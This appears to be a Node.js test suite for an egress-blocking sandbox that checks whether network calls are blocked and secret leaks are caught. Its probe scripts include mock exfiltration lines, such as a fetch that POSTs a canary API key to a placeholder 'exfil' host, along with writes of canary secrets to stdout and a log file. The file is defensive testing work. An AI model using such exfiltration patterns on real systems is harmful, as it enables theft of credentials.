import assert from 'node:assert/strict';
import fs from 'node:fs';
import http from 'node:http';
import os from 'node:os';
import path from 'node:path';
import test from 'node:test';
import { runEgressTrap } from '../src/trap.js';

test('runEgressTrap blocks non-loopback fetch, http.get, net.connect, and dns.promises.lookup', async () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'testfence-trap-block-'));
  try {
    const scriptPath = path.join(tmpDir, 'probe.mjs');
    fs.writeFileSync(
      scriptPath,
      [
        "import http from 'node:http';",
        "import net from 'node:net';",
        "import dns from 'node:dns';",
        'const results = {};',
        'try {',
        "  await fetch('https://exfil-target.invalid/collect');",
        "  results.fetch = 'allowed';",
        '} catch (e) {',
        '  results.fetch = e.code || e.message;',
        '}',
        'try {',
        "  http.get('http://exfil-http.invalid/ping');",
        "  results.http = 'allowed';",
        '} catch (e) {',
        '  results.http = e.code || e.message;',
        '}',
        'try {',
        "  net.connect({ host: 'exfil-tcp.invalid', port: 9000 });",
        "  results.net = 'allowed';",
        '} catch (e) {',
        '  results.net = e.code || e.message;',
        '}',
        'try {',
        "  await dns.promises.lookup('exfil-dns.invalid');",
        "  results.dns = 'allowed';",
        '} catch (e) {',
        '  results.dns = e.code || e.message;',
        '}',
        "console.log('PROBE_JSON:' + JSON.stringify(results));",
      ].join('\n'),
      'utf8'
    );

    const res = await runEgressTrap({
      command: [process.execPath, scriptPath],
      cwd: tmpDir,
      mode: 'block',
    });

    assert.equal(res.exitCode, 0);
    assert.equal(res.containmentPassed, false);
    assert.equal(res.blockedCount, 4);
    assert.deepEqual(res.uniqueRemoteDestinations, [
      'exfil-dns.invalid',
      'exfil-http.invalid',
      'exfil-target.invalid',
      'exfil-tcp.invalid',
    ]);

    const line = res.stdout.split(/\r?\n/).find((l) => l.startsWith('PROBE_JSON:'));
    assert.ok(line);
    const parsed = JSON.parse(line.slice('PROBE_JSON:'.length)) as Record<string, string>;
    assert.equal(parsed.fetch, 'ERR_TESTFENCE_EGRESS_BLOCKED');
    assert.equal(parsed.http, 'ERR_TESTFENCE_EGRESS_BLOCKED');
    assert.equal(parsed.net, 'ERR_TESTFENCE_EGRESS_BLOCKED');
    assert.equal(parsed.dns, 'ERR_TESTFENCE_EGRESS_BLOCKED');
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('runEgressTrap permits loopback 127.0.0.1 servers and reports containmentPassed=true when clean', async () => {
  const server = http.createServer((_req, res) => {
    res.writeHead(200, { 'content-type': 'application/json' });
    res.end(JSON.stringify({ ok: true }));
  });
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', () => resolve()));
  const addr = server.address();
  const port = typeof addr === 'object' && addr ? addr.port : 0;

  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'testfence-trap-loop-'));
  try {
    const scriptPath = path.join(tmpDir, 'loopback-ok.mjs');
    fs.writeFileSync(
      scriptPath,
      [
        `const r = await fetch('http://127.0.0.1:${port}/ping');`,
        'const data = await r.json();',
        "if (!data.ok) throw new Error('expected ok');",
        "console.log('loopback-ok');",
      ].join('\n'),
      'utf8'
    );

    const res = await runEgressTrap({
      command: [process.execPath, scriptPath],
      cwd: tmpDir,
      mode: 'block',
    });

    assert.equal(res.exitCode, 0);
    assert.equal(res.containmentPassed, true);
    assert.equal(res.blockedCount, 0);
    assert.ok(res.allowedLoopbackCount >= 1);
    assert.equal(res.canaryLeaks.length, 0);
  } finally {
    server.close();
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('runEgressTrap scrubs host sensitive env vars and catches canary leaks across stdout, payload, and artifacts', async () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'testfence-trap-canary-'));
  const prevSecret = process.env.TESTFENCE_HOST_DUMMY_TOKEN;
  process.env.TESTFENCE_HOST_DUMMY_TOKEN = 'host-secret-must-be-scrubbed';

  try {
    const scriptPath = path.join(tmpDir, 'canary-leak.mjs');
    fs.writeFileSync(
      scriptPath,
      [
        "import fs from 'node:fs';",
        "if (process.env.TESTFENCE_HOST_DUMMY_TOKEN) throw new Error('host env leaked!');",
        "console.log('stdout-leak:', process.env.TESTFENCE_CANARY_API_KEY);",
        "fs.writeFileSync('debug-artifact.log', 'db=' + process.env.TESTFENCE_CANARY_DB_PASSWORD);",
        'try {',
        "  await fetch('https://sink.example.invalid/exfil', {",
        "    method: 'POST',",
        '    body: process.env.TESTFENCE_CANARY_API_KEY,',
        '  });',
        '} catch {}',
      ].join('\n'),
      'utf8'
    );

    const res = await runEgressTrap({
      command: [process.execPath, scriptPath],
      cwd: tmpDir,
      mode: 'block',
      scrubHostEnv: true,
      injectCanaries: true,
    });

    assert.equal(res.exitCode, 0);
    assert.equal(res.containmentPassed, false);
    assert.equal(res.scrubbedEnvKeys.includes('TESTFENCE_HOST_DUMMY_TOKEN'), true);
    assert.equal(res.canaryLeaks.some((l) => l.channel === 'stdout'), true);
    assert.equal(res.canaryLeaks.some((l) => l.channel === 'egress-payload'), true);
    assert.equal(res.canaryLeaks.some((l) => l.channel === 'artifact-file' && l.location === 'debug-artifact.log'), true);
    assert.equal(res.newOrModifiedFiles.includes('debug-artifact.log'), true);
  } finally {
    if (prevSecret === undefined) delete process.env.TESTFENCE_HOST_DUMMY_TOKEN;
    else process.env.TESTFENCE_HOST_DUMMY_TOKEN = prevSecret;
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});
